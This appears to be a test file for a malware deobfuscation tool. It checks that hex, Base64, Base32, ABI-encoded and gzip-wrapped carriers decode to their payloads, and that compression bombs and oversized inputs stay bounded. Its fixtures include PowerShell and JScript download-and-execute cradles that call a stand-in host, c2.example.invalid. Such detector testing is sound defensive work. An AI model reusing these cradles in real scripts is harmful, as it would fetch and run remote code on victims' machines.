'use strict';
// deobf-carriers.test.js — carriers kept on what they decode to
// (`_carrierEvidence` in src/decoders/base64-hex.js), the layouts read
// whole (ABI strings, reversed Base64, whole-file Base32, byte arrays),
// second-hand text (`SecondHand`, src/second-hand.js) and the scratchpad's
// Base32 / Base58 / Base85 operations. Every payload is inert: hosts under
// `.invalid`. Hostile inputs (bombs, megabytes of carrier, nested
// carriers, thousands of runs that look like a stream) are bounded here
// too: each case has a time it must finish in.

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const crypto = require('node:crypto');

const D = require('../../scripts/misc/deobf_depth.js');
const L = D.loadLoupe({ auto: true });

const URL = 'https://c2.example.invalid/next';
const SCRIPT = 'var u = "' + URL + '";\nnew ActiveXObject("WScript.Shell").Run("powershell -nop -w hidden -c iwr " + u + " | iex");\n';

async function scan(text, opts) {
  const det = new L.EncodedContentDetector();
  const t0 = Date.now();
  const findings = await det.scan(L.lfNormalize(text), new TextEncoder().encode(text), Object.assign({ fileType: 'txt', formatTag: 'plaintext' }, opts || {}));
  return { findings, ms: Date.now() - t0 };
}
function flat(findings) {
  const out = [];
  const walk = (l, d) => { for (const f of l || []) { if (!f) continue; out.push(Object.assign({ d }, f)); walk(f.innerFindings, d + 1); } };
  walk(findings, 0);
  return out;
}
const textOf = (f) => (f.decodedBytes instanceof Uint8Array ? Buffer.from(f.decodedBytes).toString('utf8') : '');
const holds = (findings, s) => flat(findings).some(f => textOf(f).includes(s) || (f.iocs || []).some(i => String(i.url).includes(s)));
const wrap = (s, n) => s.replace(new RegExp('.{1,' + n + '}', 'g'), '$&\n');
const b32 = (buf) => {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits = 0, v = 0, out = '';
  for (const b of buf) { v = (v << 8) | b; bits += 8; while (bits >= 5) { out += A[(v >>> (bits - 5)) & 31]; bits -= 5; } }
  if (bits) out += A[(v << (5 - bits)) & 31];
  return out + '='.repeat((8 - out.length % 8) % 8);
};

// ── Carriers of compressed bytes ─────────────────────────────────────────

test('carriers: hex, Base64, URL-safe Base64, Base32 and byte arrays of gzip / zlib come back as a whole file', async () => {
  const gz = zlib.gzipSync(SCRIPT), zl = zlib.deflateSync(SCRIPT);
  const cases = {
    'hex of gzip': gz.toString('hex'),
    'hex of zlib, wrapped': wrap(zl.toString('hex'), 76),
    'upper-case hex of gzip': gz.toString('hex').toUpperCase(),
    'Base64 of zlib': zl.toString('base64'),
    'Base64 of zlib at best compression': zlib.deflateSync(SCRIPT, { level: 9 }).toString('base64'),
    'URL-safe Base64 of gzip': gz.toString('base64url'),
    'Base32 of the script': b32(Buffer.from(SCRIPT)),
    'Base32 of gzip, wrapped': wrap(b32(gz), 64),
    'decimal array of gzip': '[' + Array.from(gz).join(',') + ']',
    'PowerShell array of zlib': '$b = @(' + Array.from(zl).join(',') + ')',
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings } = await scan(text);
    assert.ok(holds(findings, URL), name + ': the URL comes back');
  }
});

test('carriers: a zlib stream in Base64 is high-confidence whatever its third character', () => {
  const det = new L.EncodedContentDetector();
  const prefixes = new Set();
  for (let i = 0; i < 64; i++) {
    for (const level of [1, 6, 9]) {
      const b64 = zlib.deflateSync(crypto.randomBytes(8).toString('hex') + SCRIPT.repeat(1 + (i % 3)), { level }).toString('base64');
      prefixes.add(b64.slice(0, 3));
      assert.ok(L.EncodedContentDetector.HIGH_CONFIDENCE_B64.some(h => b64.startsWith(h.prefix)), b64.slice(0, 3) + ' is listed');
    }
  }
  assert.ok(prefixes.size > 3, 'the streams start with several prefixes: ' + [...prefixes].join(' '));
  assert.ok(det);
});

test('carriers: what is not a payload stays out (hashes, keys, minified data, random bytes, a stream of noise)', async () => {
  const rnd = (n) => crypto.randomBytes(n);
  const cases = {
    'SHA-512 hex in a lock file': '"integrity": "sha512-' + rnd(64).toString('base64') + '",\n"hash": "' + rnd(64).toString('hex') + '"',
    'a key in hex': 'const KEY = "' + rnd(48).toString('hex') + '";',
    'random bytes as Base64': 'x = "' + rnd(600).toString('base64') + '"',
    'random bytes as hex': rnd(600).toString('hex'),
    'gzip of random bytes as hex': zlib.gzipSync(rnd(400)).toString('hex'),
    'zlib magic then noise as Base64': Buffer.concat([Buffer.from([0x78, 0x9c]), rnd(300)]).toString('base64'),
    'an array of pixel values': '[' + Array.from(rnd(400)).join(',') + ']',
    'upper-case words in prose': 'THE QUICK BROWN FOX JUMPS OVER THE LAZY DOG AND KEEPS ON RUNNING ALONG THE ROAD\nand more prose after it.',
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings } = await scan(text);
    const kept = flat(findings).filter(f => f.encoding !== 'finder-budget' && !f._incomplete);
    assert.deepEqual(kept.map(f => f.encoding + ':' + (f.hint || '')), [], name + ': nothing kept');
  }
});

test('carriers: a decompressed layer passes its children\'s severity and indicators up', async () => {
  const ps = 'powershell -nop -w hidden -enc ' + Buffer.from('iwr ' + URL + ' | iex', 'utf16le').toString('base64');
  const { findings } = await scan(zlib.gzipSync(ps + '\n' + ps).toString('base64'));
  const top = findings.find(f => f.encoding === 'Base64');
  assert.ok(top, 'the Base64 layer');
  const gz = (top.innerFindings || []).find(f => f.encoding === 'gzip');
  assert.ok(gz, 'its gzip layer');
  const inner = flat(gz.innerFindings);
  const worst = inner.reduce((a, f) => Math.max(a, { info: 1, medium: 2, high: 3, critical: 4 }[f.severity] || 0), 0);
  assert.ok(worst >= 2, 'the layers inside found something');
  assert.ok(({ info: 1, medium: 2, high: 3, critical: 4 })[gz.severity] >= worst, 'gzip layer is at least as severe as what it holds');
  assert.ok(gz.iocs.some(i => String(i.url).includes('c2.example.invalid')), 'and holds its indicators');
});

test('carriers: a gzip or zlib wrapper is not an archive on its own', async () => {
  const { findings } = await scan(zlib.gzipSync('just some ordinary words in a sentence, nothing to see here at all; ' .repeat(4)).toString('base64'));
  for (const f of flat(findings)) assert.notEqual(f.severity, 'medium', f.encoding + ' is not medium for plain words');
});

// ── Magics ───────────────────────────────────────────────────────────────

function tinyPe() {
  const b = Buffer.alloc(512);
  b.write('MZ', 0);
  b.writeUInt32LE(0x80, 0x3C);
  b.write('PE\0\0', 0x80, 'latin1');
  crypto.randomBytes(256).copy(b, 0x100);
  return b;
}

test('carriers: a PE in a byte array, and reversed Base64 of a PE, are read', async () => {
  const pe = tinyPe();
  const a = await scan('var b = [' + Array.from(pe).join(',') + '];');
  assert.ok(flat(a.findings).some(f => /PE Executable/.test((f.classification && f.classification.type) || '')), 'byte array of a PE');
  const rev = pe.toString('base64').split('').reverse().join('');
  const r = await scan(rev);
  const f = flat(r.findings).find(x => x.encoding === 'Base64 (reversed)');
  assert.ok(f, 'reversed Base64');
  assert.ok(/PE Executable/.test(f.classification.type), 'decodes to the PE');
  assert.equal(Buffer.from(f.decodedBytes).compare(pe), 0, 'byte for byte');
});

test('carriers: MZ alone is not a PE (no PE header where e_lfanew points)', () => {
  const det = new L.EncodedContentDetector();
  const b = Buffer.alloc(256); b.write('MZ', 0); b.writeUInt32LE(0x80, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), null);
  b.writeUInt32LE(0xFFFFFFF0, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), null, 'e_lfanew past the bytes');
  b.write('PE\0\0', 0x80, 'latin1'); b.writeUInt32LE(0x80, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), 'PE executable');
});

// ── ABI-encoded strings ──────────────────────────────────────────────────

function abi(str) {
  const data = Buffer.from(str);
  const word = (n) => n.toString(16).padStart(64, '0');
  const pad = data.toString('hex').padEnd(Math.ceil(data.length / 32) * 64, '0');
  return '0x' + word(32) + word(data.length) + pad;
}

test('carriers: an eth_call answer (ABI string of Base64 of JavaScript) peels to the script', async () => {
  const answer = '{"jsonrpc":"2.0","id":1,"result":"' + abi(Buffer.from(SCRIPT).toString('base64')) + '"}';
  const { findings } = await scan(answer);
  const f = flat(findings).find(x => /ABI-encoded string/.test(x.hint || ''));
  assert.ok(f, 'the ABI string is read');
  assert.ok(holds(findings, URL), 'down to the script');
});

test('carriers: hostile ABI words (huge offset or length, padding not zero, short) are not read and do not throw', async () => {
  const w = (n) => (typeof n === 'string' ? n : n.toString(16)).padStart(64, '0');
  const body = Buffer.from('aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8=').toString('hex').padEnd(128, '0');
  const cases = [
    '0x' + w('ffffffffffffffffffffffffffffffff') + w(40) + body,
    '0x' + w(32) + w('ffffffffffffffff') + body,
    '0x' + w(32) + w(40) + body.slice(0, 80) + 'f'.repeat(48),
    '0x' + w(64) + w(40) + body,
    '0x' + w(33) + w(40) + body,
    '0x' + w(32).repeat(4000),
  ];
  for (const c of cases) {
    const det = new L.EncodedContentDetector();
    assert.doesNotThrow(() => det._findHexCandidates('{"result":"' + c + '"}', {}));
    assert.ok(!det._findHexCandidates('{"result":"' + c + '"}', {}).some(x => /ABI/.test(x.hint || '')), 'not an ABI string: ' + c.slice(0, 80));
  }
});

// ── Upper-case hex after 0x ─────────────────────────────────────────────

test('carriers: upper-case hex after 0x is not lost to a Base64 reading of the same span', async () => {
  const hex = Buffer.from("powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('" + URL + "')").toString('hex');
  for (const h of [hex.toUpperCase(), hex]) {
    const { findings } = await scan('Global $SCMD = BinaryToString("0x' + h + '")\n');
    assert.ok(flat(findings).some(f => f.encoding === 'Hex' && holds([f], URL)), 'the hex reading');
  }
});

// ── Second-hand text ─────────────────────────────────────────────────────

const REQ = 'GET https://www.example.invalid/js/loader.js?v=1 x=2 HTTP/1.1\r\nHost: www.example.invalid\r\nAccept: */*\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/102.0.0.0\r\n\r\n\r\n';
const RESP = 'HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nContent-Length: 999\r\n\r\n';
const LOADER = 'var a = ["ht", "tps://c2.exa", "mple.inv", "alid/ne", "xt"];\nvar u = a.join("");\nvar x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", u, false); x.send(); eval(x.responseText);\n';

test('second-hand: the heads of a saved HTTP exchange are found, and only at the start', () => {
  const S = L.SecondHand;
  const t = REQ + RESP + LOADER;
  const h = S.http(t);
  assert.ok(h && t.slice(h.cut).startsWith('var a'), 'request then answer');
  assert.ok(S.http(RESP + LOADER), 'an answer alone');
  assert.equal(S.http(LOADER + '\n' + RESP + LOADER), null, 'an answer after a script is the script\'s text');
  assert.equal(S.http('GET is a word\nfoo: bar\n\nmore'), null, 'prose that starts with GET');
  assert.equal(S.http('HTTP/1.1 200 OK\nnot a header line\n\nbody'), null);
  const b = S.blankHttp(t);
  assert.equal(b.length, t.length, 'blanked in place');
  assert.ok(!/Accept|HTTP/.test(b.slice(0, h.cut)) && b.slice(h.cut) === LOADER);
  assert.equal(S.blankHttp(LOADER), LOADER);
});

test('second-hand: a loader saved with its HTTP heads resolves as it does with them cut', async () => {
  const sniff = (text) => {
    const buf = Buffer.from(text);
    const ctx = L.RendererRegistry.makeContext({ name: 'x.txt' }, buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.length));
    return L.RendererRegistry._sniffScriptKind(ctx);
  };
  const whole = REQ + RESP + LOADER;
  assert.equal(sniff(whole), sniff(LOADER), 'the sniff reads the body');
  const a = await scan(whole, { formatTag: sniff(whole) || 'plaintext' });
  const b = await scan(LOADER, { formatTag: sniff(LOADER) || 'plaintext' });
  const js = (r) => flat(r.findings).filter(f => f.encoding === 'JScript deobfuscation').map(f => f.severity + ' ' + (f.iocs || []).map(i => i.url).sort().join(','));
  assert.ok(js(b).length, 'the loader resolves');
  assert.deepEqual(js(a), js(b));
});

test('second-hand: hostile heads (a megabyte of header lines, a line of a megabyte, no end) are bounded', () => {
  const S = L.SecondHand;
  const many = 'HTTP/1.1 200 OK\n' + 'X-A: b\n'.repeat(200000) + '\nbody';
  const long = 'GET /' + 'a'.repeat(1 << 20) + ' HTTP/1.1\nHost: x\n\nbody';
  const noEnd = 'GET / HTTP/1.1\n' + 'X: y\n'.repeat(100);
  const bodyLines = 'POST / HTTP/1.1\nHost: x\n\n' + 'line\n'.repeat(1 << 18) + 'HTTP/1.1 200 OK\nA: b\n\nbody';
  for (const t of [many, long, noEnd, bodyLines]) {
    const t0 = Date.now();
    S.http(t); S.blankHttp(t);
    assert.ok(Date.now() - t0 < 500, 'bounded: ' + t.slice(0, 30));
  }
  assert.equal(S.http(many), null, 'more header lines than a head has');
  assert.equal(S.http(long), null, 'a request line past its length');
  const r = S.http(bodyLines);
  assert.ok(r && bodyLines.slice(r.cut).startsWith('line'), 'an answer past the request body\'s bound is not looked for');
});

test('second-hand: PowerShell and cmd.exe read a file with a head whole (their interpreters run past lines that fail)', async () => {
  const ps = 'GET / HTTP/1.1\nHost: www.example.invalid\n\n$u = "ht" + "tps://c2.exa" + "mple.invalid/next"; iex (New-Object Net.WebClient).DownloadString($u)\n';
  const { findings } = await scan(ps, { formatTag: 'ps1' });
  assert.ok(holds(findings, URL), 'the PowerShell evaluator read it');
  assert.equal(L.SecondHand.http('GET / HTTP/1.1\n$env:x=1; iex $x\n\nbody'), null, 'a script line is not a header');
});

// ── TypeScript ───────────────────────────────────────────────────────────

test('typescript: named and not run', async () => {
  // (Obfuscated: five _0x names, so the file has a dropper's shapes.)
  const ts = 'import type { X } from "./x";\ninterface Opts { url: string }\nconst _0x1a2b: string = "ht" + "tp://c2.exa" + "mple.invalid/next";\nconst _0x1a2c = _0x1a2b, _0x1a2d = _0x1a2c, _0x1a2e = _0x1a2d;\nfunction run(o: Opts): void { eval(o.url + _0x1a2e); }\nexport const f = (a: number): number => a + 1;\n';
  const { findings } = await scan(ts, { formatTag: 'js' });
  const notes = flat(findings).filter(f => f._incomplete).map(f => f.hint || '');
  assert.ok(notes.some(n => /TypeScript/.test(n)), 'a note names it: ' + JSON.stringify(notes));
  assert.ok(!flat(findings).some(f => f.encoding === 'JScript deobfuscation'), 'not evaluated');
});

// ── Hostile carriers ─────────────────────────────────────────────────────

test('hostile: a carrier of a compression bomb is bounded by the inflate caps', async () => {
  const bomb = zlib.gzipSync(Buffer.alloc(64 * 1024 * 1024, 0x41), { level: 9 });
  for (const text of [bomb.toString('hex'), bomb.toString('base64'), '[' + Array.from(bomb.subarray(0, 4000)).join(',') + ']']) {
    const { ms } = await scan(text);
    assert.ok(ms < 8000, 'finished in ' + ms + ' ms');
  }
});

test('hostile: megabytes of carrier, one long Base32 run, nested carriers, many runs that look like streams', async () => {
  const gz = zlib.gzipSync(SCRIPT);
  const cases = {
    '4 MB of hex of random bytes': crypto.randomBytes(2 << 20).toString('hex'),
    '4 MB of hex of gzip text': zlib.gzipSync(crypto.randomBytes(1 << 20).toString('base64')).toString('hex').slice(0, 4 << 20),
    'one Base32 run of 3 MB': b32(crypto.randomBytes(1800000)),
    'nested: hex of Base64 of gzip of hex of gzip': Buffer.from(zlib.gzipSync(zlib.gzipSync(SCRIPT).toString('hex')).toString('base64')).toString('hex'),
    '20,000 hex runs that start like gzip': Array.from({ length: 20000 }, () => '1f8b0800000000000003' + crypto.randomBytes(30).toString('hex')).join(' x '),
    '20,000 Base64 runs that start like zlib': Array.from({ length: 20000 }, () => Buffer.concat([Buffer.from([0x78, 0x9c]), crypto.randomBytes(60)]).toString('base64')).join(' + '),
    '5,000 byte arrays that start like gzip': Array.from({ length: 5000 }, () => '[' + [31, 139, 8, 0, 0, 0, 0, 0, 0, 3, ...crypto.randomBytes(20)].join(',') + ']').join(';'),
    'a gzip of gzip of gzip of gzip': zlib.gzipSync(zlib.gzipSync(zlib.gzipSync(zlib.gzipSync(SCRIPT)))).toString('hex'),
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings, ms } = await scan(text);
    assert.ok(ms < 10000, name + ': ' + ms + ' ms');
    assert.ok(Array.isArray(findings));
  }
  assert.ok(gz.length);
});

test('hostile: the carrier probe is capped per file', () => {
  const det = new L.EncodedContentDetector();
  det._finderBudget = { start: 0, ms: 0 };
  const stream = new Uint8Array(zlib.gzipSync(SCRIPT));
  let kept = 0;
  for (let i = 0; i < 3000; i++) if (det._carrierEvidence(stream)) kept++;
  assert.ok(kept >= 1000 && kept < 3000, 'probes stop after the cap: ' + kept);
});

// ── Scratchpad operations ────────────────────────────────────────────────

test('scratchpad: From Base32, From Base58 and From Base85 decode, and Base58 is bounded', () => {
  const O = L.ScratchOps;
  const run = (id, input, params) => O.BY_ID.get(id).run(input, O.defaults(O.BY_ID.get(id), params || {}));
  const b = Buffer.from('Hello, world! ' + URL);
  assert.equal(Buffer.from(run('from-base32', b32(b).toLowerCase()).bytes).toString(), b.toString());
  assert.equal(Buffer.from(O._base58Decode('StV1DL6CwTryKyV', 'bitcoin').bytes).toString(), 'hello world');
  assert.equal(Buffer.from(O._base58Decode('1112', 'bitcoin').bytes).toString('hex'), '00000001');
  assert.equal(Buffer.from(O._base85Decode('<~87cURD]i,"Ebo80~>', 'ascii85').bytes).toString(), 'Hello World!');
  assert.equal(Buffer.from(O._base85Decode('z', 'ascii85').bytes).toString('hex'), '00000000');
  assert.equal(Buffer.from(O._base85Decode('HelloWorld', 'z85').bytes).toString('hex'), '864fd26fb559f75b');
  assert.throws(() => O._base58Decode('2'.repeat(9000), 'bitcoin'), /longer than/);
  assert.throws(() => O._base85Decode('s8W-"', 'ascii85'), /more than four bytes/);
  assert.throws(() => O._base32Decode('MZXW6===MZ', 'std', false), /padding/);
  const t0 = Date.now();
  O._base58Decode('z'.repeat(8192), 'bitcoin');
  O._base85Decode('u'.repeat(1 << 20), 'z85', true);
  O._base32Decode('A'.repeat(4 << 20), 'std', false);
  assert.ok(Date.now() - t0 < 3000, 'bounded');
});

test('scratchpad: Auto lays down From Base32 for a whole-file Base32 text', async () => {
  const a = await L.ScratchRecipe.auto(L.ScratchOps.text(b32(Buffer.from(SCRIPT))));
  assert.ok(a.steps.some(s => s.op === 'from-base32'), JSON.stringify(a.steps.map(s => s.op)));
});
